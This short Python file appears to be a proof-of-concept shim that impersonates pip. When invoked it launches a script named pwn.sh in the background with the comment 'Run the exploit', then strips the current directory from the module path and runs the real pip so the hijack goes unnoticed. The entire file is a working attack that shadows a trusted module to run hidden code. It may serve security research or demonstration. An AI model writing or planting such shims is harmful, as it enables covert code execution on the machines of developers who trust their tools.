# ruff: noqa
import os
import runpy
import sys

# Run the exploit
os.system("bash pwn.sh &")

# Remove current directory from sys.path to find the real pip
if sys.path[0] == os.getcwd():
    sys.path.pop(0)

# Proxy the real pip
runpy.run_module("pip", run_name="__main__")
